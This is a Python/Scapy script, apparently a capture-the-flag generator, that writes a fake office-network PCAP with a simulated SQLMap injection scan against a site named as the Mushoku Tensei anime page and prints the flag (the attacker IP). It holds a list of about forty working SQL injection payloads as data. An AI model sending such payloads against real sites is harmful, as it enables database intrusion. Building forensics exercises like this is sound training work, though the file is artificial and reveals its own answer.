# generate_pcap_sqlmap_jp.py - 無職転生公式サイトへのSQLMap攻撃
from scapy.all import *
from scapy.layers.l2 import Dot1Q
from scapy.layers.inet6 import IPv6, ICMPv6EchoRequest
from scapy.layers.dhcp import BOOTP, DHCP
from scapy.layers.dns import DNS, DNSQR, DNSRR
from collections import defaultdict
import random
import datetime
import urllib.parse

# ============ 設定 ============
攻撃者IP     = "198.51.100.77"      # 攻撃者のIP（これがフラグ）
攻撃者MAC    = "00:0c:29:de:ad:be"
標的ドメイン = "mushokutensei.jp"
標的IP       = "203.0.113.80"       # 公式サイトのサーバーIP
標的MAC      = "00:50:56:aa:bb:cc"
出力ファイル = "office_traffic.pcap"

パケット一覧 = []

# ============================================================
# ユーティリティ：完全なTCPストリームを生成
# ============================================================
def TCPストリーム(送信元IP, 送信元MAC, 宛先IP, 宛先MAC, 送信元ポート, 宛先ポート,
                  リクエスト, レスポンス):
    クライアントSEQ = random.randint(1000, 50000)
    サーバSEQ      = random.randint(60000, 100000)
    結果 = []

    # SYN
    結果.append(Ether(src=送信元MAC, dst=宛先MAC)/
                IP(src=送信元IP, dst=宛先IP)/
                TCP(sport=送信元ポート, dport=宛先ポート, flags="S", seq=クライアントSEQ))
    # SYN-ACK
    結果.append(Ether(src=宛先MAC, dst=送信元MAC)/
                IP(src=宛先IP, dst=送信元IP)/
                TCP(sport=宛先ポート, dport=送信元ポート, flags="SA", seq=サーバSEQ, ack=クライアントSEQ+1))
    # ACK
    結果.append(Ether(src=送信元MAC, dst=宛先MAC)/
                IP(src=送信元IP, dst=宛先IP)/
                TCP(sport=送信元ポート, dport=宛先ポート, flags="A", seq=クライアントSEQ+1, ack=サーバSEQ+1))

    # リクエスト
    if リクエスト:
        結果.append(Ether(src=送信元MAC, dst=宛先MAC)/
                    IP(src=送信元IP, dst=宛先IP)/
                    TCP(sport=送信元ポート, dport=宛先ポート, flags="PA",
                        seq=クライアントSEQ+1, ack=サーバSEQ+1)/
                    Raw(load=リクエスト))
        結果.append(Ether(src=宛先MAC, dst=送信元MAC)/
                    IP(src=宛先IP, dst=送信元IP)/
                    TCP(sport=宛先ポート, dport=送信元ポート, flags="A",
                        seq=サーバSEQ+1, ack=クライアントSEQ+1+len(リクエスト)))

    # レスポンス（1400バイトごとに分割）
    if レスポンス:
        チャンクサイズ = 1400
        for i in range(0, len(レスポンス), チャンクサイズ):
            セグメント = レスポンス[i:i+チャンクサイズ]
            最後 = (i + チャンクサイズ) >= len(レスポンス)
            フラグ = "FPA" if 最後 else "PA"
            結果.append(Ether(src=宛先MAC, dst=送信元MAC)/
                        IP(src=宛先IP, dst=送信元IP)/
                        TCP(sport=宛先ポート, dport=送信元ポート, flags=フラグ,
                            seq=サーバSEQ+1+i, ack=クライアントSEQ+1+len(リクエスト or b""))/
                        Raw(load=セグメント))
    else:
        結果.append(Ether(src=宛先MAC, dst=送信元MAC)/
                    IP(src=宛先IP, dst=送信元IP)/
                    TCP(sport=宛先ポート, dport=送信元ポート, flags="FA",
                        seq=サーバSEQ+1, ack=クライアントSEQ+1+len(リクエスト or b"")))

    return 結果

# ============================================================
# パート1：SQLMap攻撃トラフィック
# ============================================================

SQLMAP_UA = "sqlmap/1.8.5#stable (https://sqlmap.org)"

# SQLインジェクションペイロード
ペイロード一覧 = [
    "1' AND '1'='1",
    "1' AND '1'='2",
    "1' ORDER BY 1-- -",
    "1' ORDER BY 10-- -",
    "1' UNION SELECT NULL-- -",
    "1' UNION SELECT NULL,NULL-- -",
    "1' AND SLEEP(5)-- -",
    "1' AND (SELECT COUNT(*) FROM information_schema.tables)>0-- -",
    "1' AND ASCII(SUBSTRING((SELECT database()),1,1))>64-- -",
    "1' AND ASCII(SUBSTRING((SELECT database()),1,1))>100-- -",
    "1' AND (SELECT 1 FROM (SELECT COUNT(*),CONCAT((SELECT database()),FLOOR(RAND(0)*2))x FROM information_schema.tables GROUP BY x)a)-- -",
    "1' AND 1=1-- -",
    "1' AND 1=2-- -",
    "1' RLIKE (SELECT (CASE WHEN (1=1) THEN 0x31 ELSE 0x30 END))-- -",
    "1' OR '1'='1'-- -",
    "1' OR 1=1-- -",
    "1' OR 1=2-- -",
    "1' HAVING 1=1-- -",
    "1' HAVING 1=2-- -",
    "1' AND EXTRACTVALUE(1,CONCAT(0x7e,(SELECT database()),0x7e))-- -",
    "1' AND UPDATEXML(1,CONCAT(0x7e,(SELECT database()),0x7e),1)-- -",
    "1' AND (SELECT * FROM (SELECT NAME_CONST(version(),1),NAME_CONST(version(),1))x)-- -",
    "1' AND (SELECT 1 FROM (SELECT COUNT(*),CONCAT(version(),FLOOR(RAND(0)*2))x FROM information_schema.tables GROUP BY x)a)-- -",
    "1' AND 1=(SELECT COUNT(*) FROM tabname)-- -",
    "1' AND 1=(SELECT COUNT(*) FROM mysql.user)-- -",
    "1' AND 1=(SELECT COUNT(*) FROM information_schema.columns)-- -",
    "1' AND LENGTH(database())>5-- -",
    "1' AND LENGTH(database())>10-- -",
    "1' AND SUBSTRING(database(),1,1)='a'-- -",
    "1' AND SUBSTRING(database(),1,1)='m'-- -",
    "1' AND 1=1 AND SLEEP(3)-- -",
    "1' AND 1=2 AND SLEEP(3)-- -",
    "1' AND IF(1=1,SLEEP(3),0)-- -",
    "1' AND IF(1=2,SLEEP(3),0)-- -",
    "1' AND BENCHMARK(5000000,MD5(1))-- -",
    "1' AND 1=(SELECT 1 FROM (SELECT 1)x)-- -",
    "1' AND 1=(SELECT 1 FROM (SELECT 1,2)x)-- -",
    "1' AND 1=(SELECT 1 FROM (SELECT 1,2,3)x)-- -",
    "1' AND 1=(SELECT 1 FROM (SELECT 1,2,3,4)x)-- -",
    "1' AND 1=(SELECT 1 FROM (SELECT 1,2,3,4,5)x)-- -",
]

標的パス = "/news/"
リクエスト数 = 80

for i in range(リクエスト数):
    ペイロード = random.choice(ペイロード一覧)
    エンコード済み = urllib.parse.quote(ペイロード)
    URI = f"{標的パス}?id={エンコード済み}"
    送信元ポート = random.randint(40000, 60000)

    リクエスト = (
        f"GET {URI} HTTP/1.1\r\n"
        f"Host: {標的ドメイン}\r\n"
        f"User-Agent: {SQLMAP_UA}\r\n"
        f"Accept: */*\r\n"
        f"Accept-Encoding: gzip, deflate\r\n"
        f"Connection: close\r\n\r\n"
    ).encode()

    if random.random() < 0.7:
        レスポンス本文 = "＜html＞＜head＞＜title＞無職転生 ニュース＜/title＞＜/head＞＜body＞＜h1＞ニュース＜/h1＞＜p＞記事が見つかりません。＜/p＞＜/body＞＜/html＞".encode("utf-8")
        レスポンス = f"HTTP/1.1 200 OK\r\nServer: nginx/1.18.0\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: {len(レスポンス本文)}\r\nConnection: close\r\n\r\n".encode() + レスポンス本文
    else:
        レスポンス本文 = "＜html＞＜head＞＜title＞500 内部サーバーエラー＜/title＞＜/head＞＜body＞＜h1＞内部サーバーエラー＜/h1＞＜p＞SQL構文エラー＜/p＞＜/body＞＜/html＞".encode("utf-8")
        レスポンス = f"HTTP/1.1 500 Internal Server Error\r\nServer: nginx/1.18.0\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: {len(レスポンス本文)}\r\nConnection: close\r\n\r\n".encode() + レスポンス本文

    パケット一覧.extend(TCPストリーム(攻撃者IP, 攻撃者MAC, 標的IP, 標的MAC,
                                    送信元ポート, 80, リクエスト, レスポンス))

print(f"[+] SQLMap攻撃トラフィック：{リクエスト数} リクエスト")

# ============================================================
# パート2：バックグラウンドトラフィック（日本のオフィス環境）
# ============================================================

ホスト一覧 = [
    ("192.168.10.11", "00:0c:29:10:10:11", "営業-PC01"),
    ("192.168.10.12", "00:0c:29:10:10:12", "営業-PC02"),
    ("192.168.20.16", "00:0c:29:20:20:16", "経理-PC02"),
    ("192.168.30.11", "00:0c:29:30:30:11", "開発-PC01"),
    ("192.168.40.11", "00:0c:29:40:40:11", "広報-PC01"),
    ("192.168.50.20", "00:0c:29:50:50:20", "ファイルサーバ"),
    ("192.168.50.30", "00:0c:29:50:50:30", "Webサーバ"),
    ("192.168.1.10",  "00:0c:29:01:01:10", "DC01"),
    ("192.168.1.1",   "00:0c:29:01:01:01", "GW01"),
    ("192.168.1.2",   "00:0c:29:01:01:02", "SW-CORE"),
]

def ランダムホスト():
    return random.choice(ホスト一覧)

# --- ARP ---
for ip, mac, 名前 in ホスト一覧:
    パケット一覧.append(Ether(src=mac, dst="ff:ff:ff:ff:ff:ff")/
                       ARP(op=1, psrc=ip, hwsrc=mac, pdst="192.168.20.1"))
    パケット一覧.append(Ether(src="00:0c:29:01:01:01", dst=mac)/
                       ARP(op=2, psrc="192.168.1.1", hwsrc="00:0c:29:01:01:01", pdst=ip, hwdst=mac))

# --- DHCP（DORA） ---
for _ in range(6):
    送信元IP, 送信元MAC, _ = ランダムホスト()
    xid = random.randint(1000, 9999)
    パケット一覧.append(Ether(src=送信元MAC, dst="ff:ff:ff:ff:ff:ff")/
                       IP(src="0.0.0.0", dst="255.255.255.255")/
                       UDP(sport=68, dport=67)/
                       BOOTP(op=1, xid=xid, chaddr=mac2str(送信元MAC))/
                       DHCP(options=[("message-type","discover"),"end"]))
    パケット一覧.append(Ether(src="00:0c:29:01:01:01", dst=送信元MAC)/
                       IP(src="192.168.1.1", dst="255.255.255.255")/
                       UDP(sport=67, dport=68)/
                       BOOTP(op=2, xid=xid, yiaddr=送信元IP, chaddr=mac2str(送信元MAC))/
                       DHCP(options=[("message-type","offer"),("server_id","192.168.1.1"),"end"]))
    パケット一覧.append(Ether(src=送信元MAC, dst="ff:ff:ff:ff:ff:ff")/
                       IP(src="0.0.0.0", dst="255.255.255.255")/
                       UDP(sport=68, dport=67)/
                       BOOTP(op=1, xid=xid, chaddr=mac2str(送信元MAC))/
                       DHCP(options=[("message-type","request"),"end"]))
    パケット一覧.append(Ether(src="00:0c:29:01:01:01", dst=送信元MAC)/
                       IP(src="192.168.1.1", dst="255.255.255.255")/
                       UDP(sport=67, dport=68)/
                       BOOTP(op=2, xid=xid, yiaddr=送信元IP, chaddr=mac2str(送信元MAC))/
                       DHCP(options=[("message-type","ack"),"end"]))

# --- DNS ---
DNSクエリ一覧 = [
    ("192.168.10.11", "00:0c:29:10:10:11", "mushokutensei.jp"),
    ("192.168.10.12", "00:0c:29:10:10:12", "yahoo.co.jp"),
    ("192.168.20.16", "00:0c:29:20:20:16", "google.co.jp"),
    ("192.168.30.11", "00:0c:29:30:30:11", "github.com"),
    ("192.168.40.11", "00:0c:29:40:40:11", "twitter.com"),
    ("192.168.10.11", "00:0c:29:10:10:11", "amazon.co.jp"),
    ("192.168.20.16", "00:0c:29:20:20:16", "rakuten.co.jp"),
    ("192.168.30.11", "00:0c:29:30:30:11", "qiita.com"),
]
for 送信元IP, 送信元MAC, クエリ名 in DNSクエリ一覧:
    for _ in range(3):
        sp = random.randint(30000, 60000)
        パケット一覧.append(Ether(src=送信元MAC, dst="00:0c:29:01:01:10")/
                           IP(src=送信元IP, dst="192.168.1.10")/
                           UDP(sport=sp, dport=53)/
                           DNS(rd=1, qd=DNSQR(qname=クエリ名)))
        パケット一覧.append(Ether(src="00:0c:29:01:01:10", dst=送信元MAC)/
                           IP(src="192.168.1.10", dst=送信元IP)/
                           UDP(sport=53, dport=sp)/
                           DNS(id=random.randint(1,65535), qr=1, aa=1, rd=1, ra=1,
                               qd=DNSQR(qname=クエリ名),
                               an=DNSRR(rrname=クエリ名, rdata="203.0.113.80")))

# --- HTTPコンテンツ（日本語） ---
HTMLトップ = """＜!DOCTYPE html＞＜html＞＜head＞＜title＞無職転生 公式サイト＜/title＞＜/head＞
＜body＞＜h1＞無職転生 ～異世界行ったら本気だす～＜/h1＞
＜p＞TVアニメ公式サイト＜/p＞＜/body＞＜/html＞""".encode("utf-8")

HTMLニュース = """＜!DOCTYPE html＞＜html＞＜head＞＜title＞ニュース＜/title＞＜/head＞
＜body＞＜h1＞最新情報＜/h1＞
＜ul＞＜li＞Blu-ray第5巻発売決定＜/li＞
＜li＞5周年記念イベント開催＜/li＞＜/ul＞＜/body＞＜/html＞""".encode("utf-8")

HTML404 = """＜!DOCTYPE html＞＜html＞＜head＞＜title＞404 Not Found＜/title＞＜/head＞
＜body＞＜h1＞404＜/h1＞＜p＞ページが見つかりません。＜/p＞＜/body＞＜/html＞""".encode("utf-8")

CSS本文 = "body{font-family:'Noto Sans JP',sans-serif;background:#1a1a1a;color:#fff}h1{color:#ff6600}".encode("utf-8")
JS本文  = "console.log('無職転生 ロード完了');".encode("utf-8")
PNG画像 = bytes([0x89, 0x50, 0x4E, 0x47, 0x0D, 0x0A, 0x1A, 0x0A]) + bytes(random.getrandbits(8) for _ in range(1500))

def HTTP取得(クライアント, パス, ホスト名, レスポンス本文, コンテンツ型, ステータス="200 OK"):
    送信元IP, 送信元MAC, _ = クライアント
    送信元ポート = random.randint(30000, 60000)
    リクエスト = (
        f"GET {パス} HTTP/1.1\r\n"
        f"Host: {ホスト名}\r\n"
        f"User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36\r\n"
        f"Accept: */*\r\n"
        f"Connection: keep-alive\r\n\r\n"
    ).encode()
    ヘッダ = (
        f"HTTP/1.1 {ステータス}\r\n"
        f"Server: nginx/1.18.0\r\n"
        f"Content-Type: {コンテンツ型}\r\n"
        f"Content-Length: {len(レスポンス本文)}\r\n"
        f"Connection: keep-alive\r\n\r\n"
    ).encode()
    パケット一覧.extend(TCPストリーム(送信元IP, 送信元MAC, 標的IP, 標的MAC,
                                    送信元ポート, 80, リクエスト, ヘッダ + レスポンス本文))

# 通常の閲覧（無職転生公式サイト）
for ユーザ in ホスト一覧[:5]:
    HTTP取得(ユーザ, "/",              "mushokutensei.jp", HTMLトップ, "text/html; charset=UTF-8")
    HTTP取得(ユーザ, "/news/",         "mushokutensei.jp", HTMLニュース, "text/html; charset=UTF-8")
    HTTP取得(ユーザ, "/css/style.css", "mushokutensei.jp", CSS本文,    "text/css")
    HTTP取得(ユーザ, "/js/main.js",    "mushokutensei.jp", JS本文,     "application/javascript")
    HTTP取得(ユーザ, "/img/logo.png",  "mushokutensei.jp", PNG画像,    "image/png")
    HTTP取得(ユーザ, "/存在しないページ", "mushokutensei.jp", HTML404,  "text/html; charset=UTF-8",
             ステータス="404 Not Found")

# --- HTTPS ---
HTTPS先一覧 = [
    ("yahoo.co.jp",   "203.0.113.90"),
    ("google.co.jp",  "142.250.1.1"),
    ("twitter.com",   "104.244.1.1"),
    ("amazon.co.jp",  "176.32.1.1"),
]
for ユーザ in ホスト一覧[:5]:
    for ホスト名, 宛先IP in HTTPS先一覧:
        送信元IP, 送信元MAC, _ = ユーザ
        送信元ポート = random.randint(30000, 60000)
        TLSハロー = bytes([0x16,0x03,0x01,0x00,0x50,0x01,0x00,0x00,0x4c,0x03,0x03]) + \
                    bytes(random.getrandbits(8) for _ in range(32)) + \
                    bytes([0x00,0x00,0x02,0x00,0x2f,0x01,0x00])
        パケット一覧.append(Ether(src=送信元MAC, dst="00:50:56:cc:dd:02")/
                           IP(src=送信元IP, dst=宛先IP)/
                           TCP(sport=送信元ポート, dport=443, flags="PA")/
                           Raw(load=TLSハロー))
        TLSサーバ = bytes([0x16,0x03,0x03,0x00,0x35,0x02,0x00,0x00,0x31,0x03,0x03]) + \
                    bytes(random.getrandbits(8) for _ in range(32)) + \
                    bytes([0x00,0x00,0x1c,0x00,0x00,0x00,0x00,0x00])
        パケット一覧.append(Ether(src="00:50:56:cc:dd:02", dst=送信元MAC)/
                           IP(src=宛先IP, dst=送信元IP)/
                           TCP(sport=443, dport=送信元ポート, flags="PA")/
                           Raw(load=TLSサーバ))

# --- SMB ---
for _ in range(10):
    送信元IP, 送信元MAC, _ = ランダムホスト()
    パケット一覧.append(Ether(src=送信元MAC, dst="00:0c:29:50:50:20")/
                       IP(src=送信元IP, dst="192.168.50.20")/
                       TCP(sport=random.randint(40000, 60000), dport=445, flags="PA")/
                       Raw(load=b"\x00\x00\x00\x54\xffSMB" + b"\x00" * 40))

# --- NFS ---
for _ in range(6):
    送信元IP, 送信元MAC, _ = ランダムホスト()
    パケット一覧.append(Ether(src=送信元MAC, dst="00:0c:29:50:50:20")/
                       IP(src=送信元IP, dst="192.168.50.20")/
                       TCP(sport=random.randint(40000, 60000), dport=2049, flags="PA")/
                       Raw(load=b"\x80\x00\x00\x00" + b"\x00" * 20))

# --- LDAP ---
for _ in range(8):
    送信元IP, 送信元MAC, _ = ランダムホスト()
    パケット一覧.append(Ether(src=送信元MAC, dst="00:0c:29:01:01:10")/
                       IP(src=送信元IP, dst="192.168.1.10")/
                       TCP(sport=random.randint(40000, 60000), dport=389, flags="PA")/
                       Raw(load=b"\x30\x0c\x02\x01\x01\x60\x07\x02\x01\x03\x04\x00\x80\x00"))

# --- SSH ---
for _ in range(5):
    送信元IP, 送信元MAC, _ = ランダムホスト()
    パケット一覧.append(Ether(src=送信元MAC, dst="00:0c:29:50:50:30")/
                       IP(src=送信元IP, dst="192.168.50.30")/
                       TCP(sport=random.randint(40000, 60000), dport=22, flags="PA")/
                       Raw(load=b"SSH-2.0-OpenSSH_8.9p1\r\n"))

# --- SNMP ---
for _ in range(4):
    送信元IP, 送信元MAC, _ = ランダムホスト()
    パケット一覧.append(Ether(src=送信元MAC, dst="00:0c:29:01:01:02")/
                       IP(src=送信元IP, dst="192.168.1.2")/
                       UDP(sport=random.randint(40000, 60000), dport=161)/
                       Raw(load=b"\x30\x26\x02\x01\x01\x04\x06public\xa0\x19\x02\x04\x00\x00\x00\x01\x02\x01\x00\x02\x01\x00\x30\x0b\x30\x09\x06\x05\x2b\x06\x01\x02\x01\x05\x00"))

# --- NTP ---
for _ in range(6):
    送信元IP, 送信元MAC, _ = ランダムホスト()
    パケット一覧.append(Ether(src=送信元MAC, dst="00:0c:29:01:01:10")/
                       IP(src=送信元IP, dst="192.168.1.10")/
                       UDP(sport=123, dport=123)/
                       Raw(load=b"\x1b" + b"\x00" * 47))

# --- ICMP ---
for _ in range(8):
    送信元IP, 送信元MAC, _ = ランダムホスト()
    宛先IP, 宛先MAC, _ = ランダムホスト()
    if 送信元IP != 宛先IP:
        パケット一覧.append(Ether(src=送信元MAC, dst=宛先MAC)/
                           IP(src=送信元IP, dst=宛先IP)/ICMP(type=8))
        パケット一覧.append(Ether(src=宛先MAC, dst=送信元MAC)/
                           IP(src=宛先IP, dst=送信元IP)/ICMP(type=0))

# --- IPv6 ---
IPv6ペア = [
    ("2001:db8:1::10", "00:0c:29:01:01:10"),
    ("2001:db8:1::20", "00:0c:29:01:01:20"),
    ("2001:db8:1::30", "00:0c:29:01:01:30"),
]
for _ in range(8):
    送信元 = random.choice(IPv6ペア)
    宛先   = random.choice(IPv6ペア)
    if 送信元 != 宛先:
        パケット一覧.append(Ether(src=送信元[1], dst=宛先[1])/
                           IPv6(src=送信元[0], dst=宛先[0])/ICMPv6EchoRequest())

# --- OSPF ---
for _ in range(3):
    パケット一覧.append(Ether(src="00:0c:29:01:01:01", dst="01:00:5e:00:00:05")/
                       IP(src="192.168.1.1", dst="224.0.0.5", proto=89)/
                       Raw(load=b"\x02\x01\x00\x2c\x0a\x0a\x01\x01\x00\x00\x00\x00" + b"\x00" * 20))

# --- BGP ---
for _ in range(3):
    パケット一覧.append(Ether(src="00:0c:29:01:01:01", dst="00:0c:29:01:01:02")/
                       IP(src="192.168.1.1", dst="192.168.1.2")/
                       TCP(sport=random.randint(40000, 60000), dport=179, flags="PA")/
                       Raw(load=b"\xff" * 16 + b"\x00\x13\x01\x04\x00\x00\x00\x00" + b"\x00" * 10))

# --- STP ---
for _ in range(3):
    パケット一覧.append(Ether(src="00:0c:29:01:01:01", dst="01:80:c2:00:00:00")/
                       Raw(load=b"\x00" * 50))

# --- VLAN ---
for _ in range(6):
    送信元IP, 送信元MAC, _ = ランダムホスト()
    宛先IP, 宛先MAC, _ = ランダムホスト()
    if 送信元IP != 宛先IP:
        VLAN_ID = random.choice([10, 20, 30, 40, 50])
        パケット一覧.append(Ether(src=送信元MAC, dst=宛先MAC)/
                           Dot1Q(vlan=VLAN_ID)/
                           IP(src=送信元IP, dst=宛先IP)/
                           TCP(sport=random.randint(30000, 60000), dport=80, flags="PA")/
                           Raw(load=b"GET / HTTP/1.1\r\nHost: mushokutensei.jp\r\n\r\n"))

print(f"[+] シャッフル前のパケット総数：{len(パケット一覧)}")

# ============================================================
# TCPセッション単位でシャッフル
# ============================================================
TCPセッション = defaultdict(list)
非TCP = []
for パケット in パケット一覧:
    if パケット.haslayer(TCP) and パケット.haslayer(IP):
        キー = (パケット[IP].src, パケット[TCP].sport, パケット[IP].dst, パケット[TCP].dport)
        逆キー = (パケット[IP].dst, パケット[TCP].dport, パケット[IP].src, パケット[TCP].sport)
        正規キー = tuple(sorted([キー, 逆キー]))
        TCPセッション[正規キー].append(パケット)
    else:
        非TCP.append(パケット)

グループ一覧 = list(TCPセッション.values()) + [[p] for p in 非TCP]
random.shuffle(グループ一覧)
パケット一覧 = [パケット for グループ in グループ一覧 for パケット in グループ]
print(f"[+] パケットを{len(グループ一覧)}個のセッショングループにシャッフル")

# ============ タイムスタンプ ============
基準時刻 = datetime.datetime(2025, 3, 15, 10, 0, 0).timestamp()
for i, パケット in enumerate(パケット一覧):
    パケット.time = 基準時刻 + i * 0.5 + random.uniform(0, 0.3)

# ============ PCAPを保存 ============
wrpcap(出力ファイル, パケット一覧)
print(f"[+] PCAPを保存しました：{出力ファイル}")
print(f"[+] フラグ：LKS{{{攻撃者IP}}}")